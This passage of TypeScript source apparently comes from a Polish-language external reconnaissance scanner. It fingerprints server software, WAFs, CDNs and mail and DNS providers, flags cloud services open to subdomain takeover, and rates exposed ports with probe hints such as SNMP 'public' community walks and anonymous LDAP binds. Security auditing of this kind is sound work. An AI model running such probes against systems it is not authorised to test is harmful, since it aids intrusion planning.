  f.risk = uniq([...(f.risk || []), ...extra]);
}
function setIfEmpty<K extends keyof Facts>(f: Facts, key: K, val: Facts[K]) {
  if (f[key] == null || f[key] === "") f[key] = val;
}
function cleanVersion(v?: string): string | undefined {
  if (!v) return undefined;
  const s = String(v).trim().replace(/^v/i, "");
  if (!s || /^(unknown|none|n\/a|undefined|null|x|\*)$/i.test(s)) return undefined;
  return s.slice(0, 40);
}
function extractVersion(raw?: string): string | undefined {
  if (!raw) return undefined;
  const match = String(raw).trim().match(/^v?(\d+(?:\.\d+){0,4}(?:[-+~][A-Za-z0-9._-]+)?)/i);
  return match ? cleanVersion(match[1]) : undefined;
}
function cpeTokens(raw: string): { part: string; vendor: string; product: string; version?: string } | null {
  const s = String(raw || "").trim();
  let part = "", vendor = "", product = "", version = "";
  if (s.startsWith("cpe:2.3:")) {
    const a = s.split(":");
    part = a[2] || ""; vendor = a[3] || ""; product = a[4] || ""; version = a[5] || "";
  } else if (s.startsWith("cpe:/")) {
    const a = s.slice(5).split(":");
    part = a[0] || ""; vendor = a[1] || ""; product = a[2] || ""; version = a[3] || "";
  } else return null;
  if (!product) return null;
  return { part, vendor, product, version: cleanVersion(version) };
}
function parseCpe(raw: string): { vendor: string; product: string; version?: string } | null {
  const t = cpeTokens(raw);
  if (!t) return null;
  const pretty = (x: string) => x.replace(/_/g, " ").replace(/\b\w/g, c => c.toUpperCase());
  const vendor = t.vendor.toLowerCase(), product = t.product.toLowerCase();
  const knownProducts: Record<string, string> = {
    "apache:http_server": "Apache HTTP Server", "microsoft:internet_information_services": "Microsoft IIS",
    "apache:tomcat": "Apache Tomcat", "nginx:nginx": "nginx", "openresty:openresty": "OpenResty",
    "php:php": "PHP", "wordpress:wordpress": "WordPress", "drupal:drupal": "Drupal",
    "djangoproject:django": "Django", "rubyonrails:rails": "Ruby on Rails", "expressjs:express": "Express.js",
    "vercel:next.js": "Next.js", "caddyserver:caddy": "Caddy", "openbsd:openssh": "OpenSSH",
    "openssl:openssl": "OpenSSL", "postgresql:postgresql": "PostgreSQL", "mysql:mysql": "MySQL",
  };
  return { vendor: t.vendor, product: knownProducts[`${vendor}:${product}`] || pretty(t.product), version: t.version };
}
function cpeToMatchString(raw: string): string | null {
  const t = cpeTokens(raw);
  if (!t) return null;
  return `cpe:2.3:a:${t.vendor}:${t.product}${t.version ? `:${t.version}` : ""}`;
}
function matchProductVersion(text: string): Array<{ name: string; version?: string }> {
  const out: Array<{ name: string; version?: string }> = [];
  const re = /\b([A-Za-z][A-Za-z0-9.+\-_]{1,30})\/(\d+(?:\.\d+){0,3}[A-Za-z0-9.\-_]*)/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(text))) out.push({ name: m[1], version: cleanVersion(m[2]) });
  return out;
}
function addTech(f: Facts, tech: Tech) {
  if (!tech?.name) return;
  const rawName = tech.name.trim();
  const canonical: Record<string, string> = {
    apache: "Apache HTTP Server", "apache httpd": "Apache HTTP Server", "microsoft iis": "Microsoft IIS",
    "express": "Express.js", "nextjs": "Next.js", "vue": "Vue.js", "tomcat": "Apache Tomcat",
    "jquery": "jQuery", "php-fpm": "PHP-FPM", "postgres": "PostgreSQL",
  };
  const name = canonical[rawName.toLowerCase()] || rawName;
  if (!name || name.length > 60) return;
  const norm = (s: string) => s.toLowerCase().replace(/\s+/g, " ").trim();
  const list = f.technologies || (f.technologies = []);
  const version = extractVersion(tech.version) || cleanVersion(tech.version);
  const sameName = list.filter(t => norm(t.name) === norm(name));
  const existing = sameName.find(t => norm(t.version || "") === norm(version || ""))
    || (version ? sameName.find(t => !t.version) : sameName.length === 1 ? sameName[0] : undefined);
  if (existing) {
    if (!existing.version && version) existing.version = version;
    if (!existing.category && tech.category) existing.category = tech.category;
    const sources = uniq([...(existing.source || "").split(" · "), tech.source].filter(Boolean));
    existing.source = sources.slice(0, 4).join(" · ");
    return;
  }
  list.push({ name, version, category: tech.category, source: tech.source });
}
function providersFromText(text: string, map: Array<[RegExp, string]>): string[] {
  const t = String(text || "").toLowerCase();
  return uniq(map.filter(([re]) => re.test(t)).map(([, name]) => name));
}
const EMAIL_PROVIDERS: Array<[RegExp, string]> = [
  [/google\.com|googlemail|_spf\.google|aspmx\.l\.google/, "Google Workspace / Gmail"],
  [/outlook\.com|office365|protection\.outlook|microsoft/, "Microsoft 365 / Exchange Online"],
  [/zoho/, "Zoho Mail"], [/protonmail|proton\.ch/, "Proton Mail"],
  [/yandex/, "Yandex Mail"], [/mail\.ru/, "Mail.ru"],
  [/qq\.com|tencent/, "Tencent / QQ Mail"], [/163\.com|126\.com|netease/, "NetEase Mail"],
  [/sendgrid|sendgrid\.net/, "SendGrid"], [/mailgun/, "Mailgun"],
  [/amazonses|amazonaws.*email|ses\.amazonaws/, "Amazon SES"],
  [/postmark|mtasv\.net/, "Postmark"], [/sparkpost|sparkpostmail/, "SparkPost"],
  [/mandrill|mcsv\.net/, "Mailchimp / Mandrill"], [/mailjet/, "Mailjet"],
  [/brevo|sendinblue/, "Brevo (Sendinblue)"], [/elasticemail/, "Elastic Email"],
  [/mailchannels/, "MailChannels"], [/proofpoint|pphosted/, "Proofpoint"],
  [/mimecast/, "Mimecast"], [/barracuda/, "Barracuda"], [/fortimail|fortinet/, "Fortinet FortiMail"],
  [/sophos/, "Sophos Email"], [/cloudflare/, "Cloudflare Email"],
  [/hostinger/, "Hostinger"], [/ovh/, "OVH"], [/ionos|1and1|1&1/, "IONOS"],
  [/seohost|home\.pl|wp\.pl|poczta\./, "Polski hosting e-mail"],
];
const SaaS_VERIFY: Array<[RegExp, string]> = [
  [/google-site-verification/i, "Google Search Console"],
  [/^MS=ms/i, "Microsoft 365"],
  [/atlassian-domain-verification/i, "Atlassian"],
  [/facebook-domain-verification/i, "Meta / Facebook"],
  [/shopify-verification/i, "Shopify"],
  [/stripe-verification/i, "Stripe"],
  [/docusign/i, "DocuSign"],
  [/zoom-verification/i, "Zoom"],
  [/adobe-idp-site-verification/i, "Adobe"],
  [/salesforce|salesforce-verification/i, "Salesforce"],
  [/slack-domain-verification/i, "Slack"],
  [/dropbox-domain-verification/i, "Dropbox"],
  [/apple-domain-verification/i, "Apple"],
  [/amazonses|amazon-verification/i, "Amazon SES"],
  [/sendgrid/i, "SendGrid"],
  [/mailgun/i, "Mailgun"],
  [/hubspot|hs-domain/i, "HubSpot"],
  [/onepage|weebly/i, "Weebly"],
  [/wix|parastorage/i, "Wix"],
  [/squarespace/i, "Squarespace"],
  [/cloudflare-verify/i, "Cloudflare"],
  [/vercel/i, "Vercel"],
  [/netlify/i, "Netlify"],
];
const HEADER_TECH: Array<[string, RegExp, string, string?]> = [
  ["server", /\bnginx(?:\/([\d.]+))?(?=\s|$)/i, "nginx", "Serwer WWW"],
  ["server", /\bApache(?:\/([\d.]+))?(?=\s|$)/i, "Apache HTTP Server", "Serwer WWW"],
  ["server", /\bMicrosoft-IIS(?:\/([\d.]+))?(?=\s|$)/i, "Microsoft IIS", "Serwer WWW"],
  ["server", /\bLiteSpeed(?:\/([\d.]+))?(?=\s|$)/i, "LiteSpeed", "Serwer WWW"],
  ["server", /\bOpenResty(?:\/([\d.]+))?(?=\s|$)/i, "OpenResty", "Serwer WWW"],
  ["server", /\bgunicorn(?:\/([\d.]+))?(?=\s|$)/i, "Gunicorn", "Aplikacja / WSGI"],
  ["server", /\buvicorn(?:\/([\d.]+))?(?=\s|$)/i, "Uvicorn", "Aplikacja / ASGI"],
  ["server", /\bCaddy(?:\/([\d.]+))?(?=\s|$)/i, "Caddy", "Serwer WWW"],
  ["server", /\bEnvoy(?:\/([\d.]+))?(?=\s|$)/i, "Envoy", "Proxy / service mesh"],
  ["server", /\bJetty(?:\(([\d.]+)\))?(?=\s|$)/i, "Jetty", "Aplikacja / Java"],
  ["server", /\bKestrel(?:\/([\d.]+))?(?=\s|$)/i, "Kestrel", "Serwer WWW / .NET"],
  ["server", /\bWerkzeug(?:\/([\d.]+))?(?=\s|$)/i, "Werkzeug", "Aplikacja / Python"],
  ["server", /\bApache-Coyote(?:\/([\d.]+))?(?=\s|$)/i, "Apache Tomcat connector", "Aplikacja / Java"],
  ["x-powered-by", /php\/([\d.]+)/i, "PHP", "Język / runtime"],
  ["x-powered-by", /express/i, "Express.js", "Framework Node.js"],
  ["x-powered-by", /asp\.net/i, "ASP.NET", "Framework .NET"],
  ["x-powered-by", /servlet/i, "Java Servlet", "Aplikacja / Java"],
  ["x-powered-by", /next\.js/i, "Next.js", "Framework JS"],
  ["x-powered-by", /nuxt/i, "Nuxt", "Framework JS"],
  ["x-powered-by", /node(?:\.js)?(?:\s*[:/]?\s*v?([\d.]+))?/i, "Node.js", "Język / runtime"],
  ["x-runtime", /ruby(?:\s*[-/]?\s*v?([\d.]+))?/i, "Ruby", "Język / runtime"],
  ["x-generator", /\bghost(?:\s*([\d.]+))?/i, "Ghost", "CMS"],
  ["x-generator", /\bmagento(?:\s*([\d.]+))?/i, "Magento", "Platforma e-commerce"],
  ["x-generator", /\bdrupal(?:\s*([\d.]+))?/i, "Drupal", "CMS"],
  ["x-generator", /\bwordpress(?:\s*([\d.]+))?/i, "WordPress", "CMS"],
  ["x-generator", /\bjoomla(?:!?(?:\s*([\d.]+))?)?/i, "Joomla", "CMS"],
  ["x-drupal-cache", /.*/, "Drupal", "CMS"],
  ["x-aspnet-version", /([\d.]+)/, "ASP.NET", "Framework .NET"],
  ["x-aspnetmvc-version", /([\d.]+)/, "ASP.NET MVC", "Framework .NET"],
  ["x-runtime", /.*/, "Ruby on Rails", "Framework Ruby"],
  ["x-vercel-id", /.*/, "Vercel", "Hosting / CDN"],
  ["x-nextjs-cache", /.*/, "Next.js", "Framework JS"],
  ["x-shopify-stage", /.*/, "Shopify", "Platforma e-commerce"],
  ["x-github-request-id", /.*/, "GitHub", "Hosting / platforma"],
  ["server", /\bVarnish\b/i, "Varnish", "Cache / reverse proxy"],
  ["server", /\bHAProxy\b/i, "HAProxy", "Proxy / load balancer"],
  ["server", /\bTengine\b/i, "Tengine", "Serwer WWW"],
  ["server", /\bBig-?IP\b/i, "F5 BIG-IP", "Load balancer / WAF"],
  ["server", /\bAmazonS3\b/i, "AWS S3", "Object storage"],
  ["server", /\bGitHub\.com\b/i, "GitHub Pages", "Hosting"],
  ["server", /\bGoogle Frontend\b|\bGFE\b/i, "Google Frontend", "CDN / edge"],
  ["server", /\bcloudflare\b/i, "Cloudflare", "CDN / edge"],
  ["x-powered-by", /django/i, "Django", "Framework Python"],
  ["x-powered-by", /laravel/i, "Laravel", "Framework PHP"],
  ["x-powered-by", /symfony/i, "Symfony", "Framework PHP"],
  ["x-powered-by", /rails/i, "Ruby on Rails", "Framework Ruby"],
  ["x-powered-by", /phusion passenger/i, "Passenger", "Serwer aplikacji"],
  ["x-generator", /\btypo3\b(?:\s*([\d.]+))?/i, "TYPO3", "CMS"],
  ["x-generator", /\bcraft(?: cms)?\b(?:\s*([\d.]+))?/i, "Craft CMS", "CMS"],
  ["x-generator", /\bwix\b(?:\s*([\d.]+))?/i, "Wix", "Platforma"],
  ["x-generator", /\bsquarespace\b(?:\s*([\d.]+))?/i, "Squarespace", "Platforma"],
  ["x-litespeed-cache", /.*/, "LiteSpeed", "Serwer WWW / cache"],
  ["x-cache", /cloudfront/i, "AWS CloudFront", "CDN / edge"],
  ["x-served-by", /cache-/i, "Fastly", "CDN / edge"],
  ["x-vercel-cache", /.*/, "Vercel", "Hosting / CDN"],
  ["x-nf-request-id", /.*/, "Netlify", "Hosting / CDN"],
  ["x-azure-ref", /.*/, "Azure Front Door", "CDN / edge"],
  ["cf-ray", /.*/, "Cloudflare", "CDN / edge"],
  ["x-amz-cf-id", /.*/, "AWS CloudFront", "CDN / edge"],
  ["x-fastly-request-id", /.*/, "Fastly", "CDN / edge"],
  ["x-sucuri-id", /.*/, "Sucuri", "WAF / CDN"],
  ["x-iinfo", /.*/, "Imperva", "WAF / CDN"],
  ["x-akamai-transformed", /.*/, "Akamai", "CDN / edge"],
];
async function getOwnIp(): Promise<string> {
  const a = await getJson("https://api.ipify.org?format=json");
  if (a?.ip) return String(a.ip);
  const b = await getJson("https://ipwho.is/");
  if (b?.ip) return String(b.ip);
  const c = await getJson("https://ipapi.co/json/");
  if (c?.ip) return String(c.ip);
  return "";
}
async function resolveDomain(domain: string): Promise<string> {
  const [a, aaaa] = await Promise.all([doh(domain, "A"), doh(domain, "AAAA")]);
  const recA = a?.Answer?.find((x: any) => Number(x.type) === 1);
  if (recA?.data) return String(recA.data);
  const rec6 = aaaa?.Answer?.find((x: any) => Number(x.type) === 28);
  if (rec6?.data) return String(rec6.data);
  return domain;
}
async function resolvePtr(ip: string): Promise<string | undefined> {
  let q = "";
  if (/^\d{1,3}(\.\d{1,3}){3}$/.test(ip)) q = `${ip.split(".").reverse().join(".")}.in-addr.arpa`;
  else {
    const hex = expandIPv6(ip);
    if (!hex) return undefined;
    q = `${hex.split("").reverse().join(".")}.ip6.arpa`;
  }
  const d = await doh(q, "PTR");
  const ptr = d?.Answer?.find((x: any) => Number(x.type) === 12)?.data;
  return ptr ? String(ptr).replace(/\.$/, "") : undefined;
}
const DNS_PROVIDERS: Array<[RegExp, string]> = [
  [/cloudflare/, "Cloudflare"], [/awsdns|route53/, "AWS Route 53"],
  [/azure-dns|azure/, "Azure DNS"], [/googledomains|google/, "Google Cloud DNS"],
  [/godaddy|domaincontrol/, "GoDaddy"], [/registrar-servers|namecheap/, "Namecheap"],
  [/ovh/, "OVH"], [/hetzner/, "Hetzner"], [/digitalocean/, "DigitalOcean"],
  [/linode|akamai/, "Akamai / Linode"], [/dnsimple/, "DNSimple"], [/nsone|\bns1\b/, "NS1"],
  [/ultradns|neustar/, "UltraDNS"], [/vercel/, "Vercel"], [/netlify/, "Netlify"],
];
function detectDnsProvider(ns: string[]): string | undefined {
  const t = ns.join(" ").toLowerCase();
  for (const [r, n] of DNS_PROVIDERS) if (r.test(t)) return n;
}
const CLOUD_PROVIDERS: Array<[RegExp, string]> = [
  [/amazon|aws|amazon data services/, "AWS (Amazon)"], [/google/, "Google Cloud"],
  [/microsoft|azure/, "Azure (Microsoft)"], [/digitalocean/, "DigitalOcean"],
  [/ovh/, "OVHcloud"], [/hetzner/, "Hetzner"], [/linode|akamai/, "Akamai / Linode"],
  [/vultr|choopa/, "Vultr"], [/contabo/, "Contabo"], [/oracle/, "Oracle Cloud"],
  [/alibaba|aliyun/, "Alibaba Cloud"], [/tencent/, "Tencent Cloud"],
  [/cloudflare/, "Cloudflare"], [/fastly/, "Fastly"], [/leaseweb/, "Leaseweb"],
  [/scaleway|online sas/, "Scaleway"], [/upcloud/, "UpCloud"], [/gcore/, "Gcore"],
  [/selectel/, "Selectel"], [/hostinger/, "Hostinger"], [/namecheap/, "Namecheap"],
  [/godaddy/, "GoDaddy"], [/ionos|1&1/, "IONOS"],
];
function detectCloudProvider(f: Facts): string | undefined {
  const t = `${f.asnName || ""} ${f.peeringName || ""} ${f.org || ""} ${f.isp || ""}`.toLowerCase();
  for (const [r, n] of CLOUD_PROVIDERS) if (r.test(t)) return n;
}
const WAF_FINGERPRINTS: Array<[RegExp, string]> = [
  [/cf-mitigated:\s*challenge|cf_clearance|__cf_bm/i, "Cloudflare challenge / bot protection"],
  [/x-sucuri-id|x-sucuri-cache|sucuri website firewall/i, "Sucuri WAF"],
  [/incap_ses|visid_incap|x-iinfo|imperva incapsula/i, "Imperva / Incapsula WAF"],
  [/x-amzn-waf-action|aws.?waf.?block/i, "AWS WAF signal"],
  [/x-wa-info|big-ip asm|f5 asm/i, "F5 BIG-IP ASM signal"],
  [/barracuda.{0,30}block|barra.{0,30}block/i, "Barracuda WAF block page"],
  [/fortiweb.{0,30}(?:block|denied)|fortigate.{0,30}web filter/i, "Fortinet web filter signal"],
  [/mod_security|modsecurity/i, "ModSecurity signal"],
  [/wordfence.{0,40}(?:blocked|firewall)|generated by wordfence/i, "Wordfence firewall signal"],
];
function detectWafFromText(text: string): string | undefined {
  const t = String(text || "").toLowerCase();
  const found = WAF_FINGERPRINTS.filter(([re]) => re.test(t)).map(([, name]) => name);
  return uniq(found).join(", ") || undefined;
}
function detectEdgeFromText(text: string): string | undefined {
  const t = String(text || "").toLowerCase();
  const signals: Array<[RegExp, string]> = [
    [/cf-ray|cf-cache-status|server:\s*cloudflare|cloudflare/i, "Cloudflare edge"],
    [/akamai|ak_bmsc|akamaiedge|edgekey/i, "Akamai edge"],
    [/x-amz-cf-id|cloudfront\.net|x-cache:\s*(?:hit|miss).*cloudfront/i, "AWS CloudFront"],
    [/x-azure-ref|azurefd\.net|azure front door/i, "Azure Front Door / CDN"],
    [/x-vercel-id|x-vercel-cache|vercel/i, "Vercel edge"],
    [/x-nf-request-id|netlify/i, "Netlify edge"],
    [/x-fastly-request-id|fastly|x-served-by:\s*cache-/i, "Fastly edge"],
    [/x-sucuri-id|sucuri/i, "Sucuri edge"],
    [/x-iinfo|incap_ses|imperva|incapsula/i, "Imperva / Incapsula edge"],
  ];
  return uniq(signals.filter(([re]) => re.test(t)).map(([, name]) => name)).join(", ") || undefined;
}
function mergeSignal(existing: string | undefined, added: string | undefined): string | undefined {
  const values = uniq([...(existing || "").split(/\s*;\s*/), ...(added || "").split(/\s*;\s*/)].map(s => s.trim()).filter(Boolean));
  return values.length ? values.join("; ") : undefined;
}
function detectNetworkType(f: Facts): string {
  const t = `${f.asnName || ""} ${f.peeringName || ""} ${f.org || ""} ${f.usageType || ""}`.toLowerCase();
  if (/university|college|school|academic|education|research|institute|uni-|\.edu\b/.test(t)) return "Edukacja / badania";
  if (/government|gov\b|ministry|municipal|city of|state of|department|agency|public administration/.test(t)) return "Administracja publiczna";
  if (/bank|financial|insurance|fintech|payment/.test(t)) return "Finanse / bankowość";
  if (/mobile|cellular|wireless|gsm|umts|lte|5g|telecom|telekom|orange|t-mobile|vodafone|play\b|plus\b/.test(t)) return "Operator / mobile";
  if (/hosting|datacenter|data center|server|cloud|vps|dedicated|colocation|transit|backbone|cdn/.test(t)) return "Hosting / datacenter";
  if (/broadband|isp\b|internet service|residential|dsl|fiber|cable|communications|networks/.test(t)) return "ISP / dostęp";
  if (/company|corp|corporation|enterprise|business|gmbh|s\.a\.|ltd|llc|inc\b/.test(t)) return "Firma / biznes";
  return "Nieokreślony";
}
const TAKEOVER_FINGERPRINTS: Array<[RegExp, string]> = [
  [/github\.io$/i, "GitHub Pages"], [/herokuapp\.com$|herokudns\.com$|herokussl\.com$/i, "Heroku"],
  [/s3[.-][a-z0-9-]*\.amazonaws\.com$|s3\.amazonaws\.com$|s3-website[.-][a-z0-9-]*\.amazonaws\.com$/i, "AWS S3"],
  [/cloudfront\.net$/i, "AWS CloudFront"], [/elasticbeanstalk\.com$/i, "AWS Elastic Beanstalk"],
  [/azurewebsites\.net$|cloudapp\.net$|cloudapp\.azure\.com$|trafficmanager\.net$|azurefd\.net$|blob\.core\.windows\.net$|azurestaticapps\.net$/i, "Azure"],
  [/netlify\.app$|netlify\.com$/i, "Netlify"], [/vercel\.app$|now\.sh$/i, "Vercel"],
  [/surge\.sh$/i, "Surge"], [/bitbucket\.io$/i, "Bitbucket"], [/wordpress\.com$/i, "WordPress.com"],
  [/ghost\.io$/i, "Ghost"], [/pantheon\.io$|pantheonsite\.io$/i, "Pantheon"],
  [/readthedocs\.io$/i, "Read the Docs"], [/statuspage\.io$/i, "Statuspage"],
  [/zendesk\.com$/i, "Zendesk"], [/freshdesk\.com$/i, "Freshdesk"], [/unbounce\.com$/i, "Unbounce"],
  [/tumblr\.com$/i, "Tumblr"], [/shopify\.com$|myshopify\.com$/i, "Shopify"],
  [/fly\.io$|fly\.dev$/i, "Fly.io"], [/onrender\.com$|render\.com$/i, "Render"],
  [/fastly\.net$/i, "Fastly"], [/edgekey\.net$|akamaiedge\.net$/i, "Akamai"],
  [/webflow\.io$/i, "Webflow"], [/web\.app$|firebaseapp\.com$/i, "Firebase"],
  [/appspot\.com$/i, "Google App Engine"], [/run\.app$/i, "Google Cloud Run"],
  [/hubspot\.net$|hs-sites\.com$/i, "HubSpot"], [/wpengine\.com$/i, "WP Engine"],
  [/pages\.dev$/i, "Cloudflare Pages"], [/workers\.dev$/i, "Cloudflare Workers"],
  [/storage\.googleapis\.com$|storage\.cloud\.google\.com$/i, "Google Cloud Storage"],
  [/repl\.co$|replit\.app$|replit\.dev$/i, "Replit"], [/glitch\.me$/i, "Glitch"],
  [/bubbleapps\.io$/i, "Bubble"], [/softr\.app$/i, "Softr"], [/notion\.site$/i, "Notion Sites"],
  [/readme\.io$/i, "ReadMe"], [/gitbook\.io$/i, "GitBook"], [/carrd\.co$/i, "Carrd"],
  [/squarespace\.com$/i, "Squarespace"], [/wixsite\.com$/i, "Wix"], [/tilda\.ws$/i, "Tilda"],
  [/strikingly\.com$/i, "Strikingly"], [/bigcartel\.com$/i, "Big Cartel"],
  [/helpscoutdocs\.com$/i, "Help Scout Docs"], [/intercom\.help$/i, "Intercom Help"],
  [/desk\.com$/i, "Desk"], [/zendesk\.com$/i, "Zendesk"],
  [/cargocollective\.com$/i, "Cargo"], [/format\.com$/i, "Format"],
  [/smugmug\.com$/i, "SmugMug"], [/podbean\.com$/i, "Podbean"],
];
function takeoverService(cname: string): string | undefined {
  for (const [r, n] of TAKEOVER_FINGERPRINTS) if (r.test(cname)) return n;
}
const TAKEOVER_DOCS: Record<string, string> = {
  "GitHub Pages": "https://docs.github.com/en/pages/configuring-a-custom-domain-for-your-github-pages-site/managing-a-custom-domain-for-your-github-pages-site",
  "Heroku": "https://devcenter.heroku.com/articles/custom-domains",
  "AWS S3": "https://docs.aws.amazon.com/AmazonS3/latest/userguide/website-hosting-custom-domain-walkthrough.html",
  "AWS CloudFront": "https://docs.aws.amazon.com/AmazonCloudFront/latest/DeveloperGuide/CNAMEs.html",
  "AWS Elastic Beanstalk": "https://docs.aws.amazon.com/elasticbeanstalk/latest/dg/customdomains.html",
  "Azure": "https://learn.microsoft.com/en-us/azure/app-service/app-service-web-tutorial-custom-domain",
  "Netlify": "https://docs.netlify.com/domains-https/custom-domains/configure-external-dns/",
  "Vercel": "https://vercel.com/docs/domains/working-with-domains/add-a-domain",
  "Fastly": "https://www.fastly.com/documentation/guides/getting-started/domains/",
  "Akamai": "https://techdocs.akamai.com/edge-diagnostics/docs/cname-verification",
  "Firebase": "https://firebase.google.com/docs/hosting/custom-domain",
  "Google App Engine": "https://cloud.google.com/appengine/docs/standard/mapping-custom-domains",
  "Google Cloud Run": "https://cloud.google.com/run/docs/mapping-custom-domains",
  "Cloudflare Pages": "https://developers.cloudflare.com/pages/configuration/custom-domains/",
  "Cloudflare Workers": "https://developers.cloudflare.com/workers/configuration/routing/custom-domains/",
  "Shopify": "https://help.shopify.com/en/manual/domains/add-a-domain/connecting-domains/connect-domain",
  "Zendesk": "https://support.zendesk.com/hc/en-us/articles/4408843382938",
  "Statuspage": "https://support.atlassian.com/statuspage/docs/configure-a-custom-domain/",
  "WordPress.com": "https://wordpress.com/support/domains/",
  "WP Engine": "https://wpengine.com/support/add-domain-in-user-portal/",
  "Bitbucket": "https://support.atlassian.com/bitbucket-cloud/docs/use-custom-domains-for-a-static-site/",
  "Fly.io": "https://fly.io/docs/networking/custom-domain/",
  "Render": "https://render.com/docs/custom-domains",
};
function takeoverDocLink(service?: string): string | undefined {
  if (!service) return undefined;
  const url = TAKEOVER_DOCS[service];
  return url ? linkHtml(url, `${service} — konfiguracja domeny`) : undefined;
}
const PORT_META: Record<number, PortMeta> = {
  20: { service: "FTP-data", category: "Pliki / udostępnianie", risk: "medium", note: "przesył danych FTP, często bez szyfrowania" },
  21: { service: "FTP", category: "Pliki / udostępnianie", risk: "high", note: "sprawdź anonimowy dostęp i szyfrowanie (FTPS)" },
  22: { service: "SSH", category: "Zdalny dostęp", risk: "medium", note: "wystawiony zdalny dostęp — sprawdź uwierzytelnianie i wersję" },
  23: { service: "Telnet", category: "Zdalny dostęp", risk: "critical", note: "protokół bez szyfrowania — natychmiastowy wektor przejęcia" },
  25: { service: "SMTP", category: "Poczta", risk: "medium", note: "sprawdź open relay, STARTTLS i banery" },
  53: { service: "DNS", category: "DNS / infrastruktura", risk: "medium", note: "sprawdź otwarty resolver i transfer strefy (AXFR)" },
  67: { service: "DHCP", category: "DNS / infrastruktura", risk: "info", note: "usługa sieciowa — sprawdź, czy DHCP nie odpowiada na zapytania z zewnątrz (ryzyko fałszywego serwera DHCP)" },
  69: { service: "TFTP", category: "Pliki / udostępnianie", risk: "high", note: "brak uwierzytelniania — sprawdź publiczne pliki" },
  88: { service: "Kerberos", category: "Windows / Active Directory", risk: "medium", note: "ekspozycja kontrolera domeny — potwierdź rolę KDC i sprawdź, czy nie pozwala na anonimowe zapytania" },
  80: { service: "HTTP", category: "Web / aplikacja", risk: "low", note: "sprawdź nagłówki, przekierowanie na HTTPS i aplikację" },
  110: { service: "POP3", category: "Poczta", risk: "medium", note: "sprawdź wymuszenie TLS (STARTTLS) i dostępność metod uwierzytelniania (np. LOGIN/PLAIN bez TLS)" },
  111: { service: "rpcbind", category: "Zdalny dostęp", risk: "high", note: "często ujawnia usługi RPC/NFS" },
  123: { service: "NTP", category: "DNS / infrastruktura", risk: "low", note: "sprawdź, czy NTP odpowiada na zapytania monlist/stats (ryzyko amplifikacji DDoS)" },
  135: { service: "MS RPC", category: "Windows / Active Directory", risk: "high", note: "powierzchnia ataku Windows RPC" },
  137: { service: "NetBIOS-NS", category: "Windows / Active Directory", risk: "high", note: "sprawdź, czy NetBIOS ujawnia nazwy hostów i udziały (nmap --script nbstat / nbtstat -A)" },
  139: { service: "NetBIOS", category: "Windows / Active Directory", risk: "high", note: "sesje SMB po NetBIOS" },
  143: { service: "IMAP", category: "Poczta", risk: "medium", note: "sprawdź wymuszenie TLS (STARTTLS) i dostępność metod uwierzytelniania (np. LOGIN/PLAIN bez TLS)" },
  161: { service: "SNMP", category: "DNS / infrastruktura", risk: "high", note: "sprawdź domyślne community (public/private) i wersję v1/v2c (snmpwalk -v2c -c public)" },
  389: { service: "LDAP", category: "Windows / Active Directory", risk: "high", note: "sprawdź anonimowy bind oraz dostęp do katalogu przez LDAPS (ldapsearch -x)" },
  443: { service: "HTTPS", category: "Web / aplikacja", risk: "low", note: "sprawdź certyfikat, nagłówki i aplikację" },
  445: { service: "SMB", category: "Windows / Active Directory", risk: "critical", note: "ekspozycja SMB — częsty wektor ransomware i zdalnego wykonania kodu; nigdy nie wystawiaj publicznie. Sprawdź wersję protokołu i podpisywanie (signing)" },
  465: { service: "SMTPS", category: "Poczta", risk: "low", note: "poczta w TLS" },
  500: { service: "IKE/IPsec", category: "Proxy / VPN", risk: "low", note: "brama VPN — potwierdź produkt i wersję (np. ike-scan), sprawdź obsługę IKEv1/aggressive mode" },
  512: { service: "rexec", category: "Zdalny dostęp", risk: "critical", note: "przestarzała usługa zdalna — usuń ekspozycję" },
  513: { service: "rlogin", category: "Zdalny dostęp", risk: "critical", note: "przestarzała usługa zdalna — usuń ekspozycję" },
  514: { service: "rsh/syslog", category: "Zdalny dostęp", risk: "critical", note: "przestarzała usługa zdalna lub otwarty syslog" },
  587: { service: "SMTP-sub", category: "Poczta", risk: "low", note: "submisja poczty z STARTTLS" },
  623: { service: "IPMI", category: "Zdalny dostęp", risk: "critical", note: "często domyślne hasła i pełna kontrola nad sprzętem" },
  631: { service: "IPP", category: "Inne", risk: "low", note: "drukarka sieciowa — sprawdź, czy wymaga uwierzytelnienia i czy nie ujawnia listy zadań/dokumentów" },
  636: { service: "LDAPS", category: "Windows / Active Directory", risk: "low", note: "LDAP w TLS" },
  873: { service: "rsync", category: "Pliki / udostępnianie", risk: "high", note: "sprawdź, czy moduły rsync są dostępne anonimowo i czy pozwalają na zapis (rsync <host>::)" },
  993: { service: "IMAPS", category: "Poczta", risk: "low", note: "IMAP w TLS" },
  995: { service: "POP3S", category: "Poczta", risk: "low", note: "POP3 w TLS" },
  1080: { service: "SOCKS", category: "Proxy / VPN", risk: "high", note: "otwarty proxy — sprawdź anonimowy dostęp" },
  1099: { service: "Java RMI", category: "Aplikacja / Java", risk: "high", note: "częste deserializacje i zdalne wywołania" },
  1194: { service: "OpenVPN", category: "Proxy / VPN", risk: "medium", note: "brama VPN — sprawdź wersję i certyfikaty" },
  1433: { service: "MSSQL", category: "Bazy danych / cache", risk: "critical", note: "baza nigdy nie powinna być publiczna" },
  1521: { service: "Oracle DB", category: "Bazy danych / cache", risk: "critical", note: "baza nigdy nie powinna być publiczna" },
  1701: { service: "L2TP", category: "Proxy / VPN", risk: "low", note: "brama VPN — potwierdź produkt/wersję i metodę uwierzytelniania (PSK/MS-CHAPv2)" },
  1723: { service: "PPTP", category: "Proxy / VPN", risk: "high", note: "przestarzały VPN z łamliwym szyfrowaniem" },
  1883: { service: "MQTT", category: "Aplikacja / IoT", risk: "high", note: "sprawdź anonimowy publish/subscribe" },
  2049: { service: "NFS", category: "Pliki / udostępnianie", risk: "critical", note: "często bez uwierzytelniania — sprawdź eksporty" },
  2181: { service: "ZooKeeper", category: "DevOps / orkiestracja", risk: "critical", note: "brak uwierzytelniania może ujawnić konfigurację klastra" },
  2375: { service: "Docker API", category: "DevOps / orkiestracja", risk: "critical", note: "niezabezpieczony Docker oznacza kontrolę nad hostem" },
  2376: { service: "Docker TLS", category: "DevOps / orkiestracja", risk: "high", note: "Docker API po TLS — sprawdź mTLS" },
  2379: { service: "etcd client", category: "DevOps / orkiestracja", risk: "critical", note: "magazyn sekretów Kubernetes" },
  2380: { service: "etcd peer", category: "DevOps / orkiestracja", risk: "critical", note: "komunikacja klastra etcd" },
